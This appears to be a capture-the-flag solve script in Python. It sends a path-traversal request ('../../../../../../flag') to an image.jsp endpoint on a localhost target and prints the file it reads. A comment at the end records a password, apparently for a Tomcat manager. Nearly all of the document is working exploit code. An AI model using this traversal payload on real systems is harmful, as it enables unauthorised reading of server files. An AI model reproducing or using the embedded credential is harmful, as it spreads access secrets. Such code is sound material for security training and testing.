import requests

TARGET = 'http://localhost:8080'

res = requests.get(TARGET + '/image.jsp', params={'file': '../../../../../../flag'})
print(res.text)


# password="P2assw0rd_4_t0mC2tM2nag3r31337"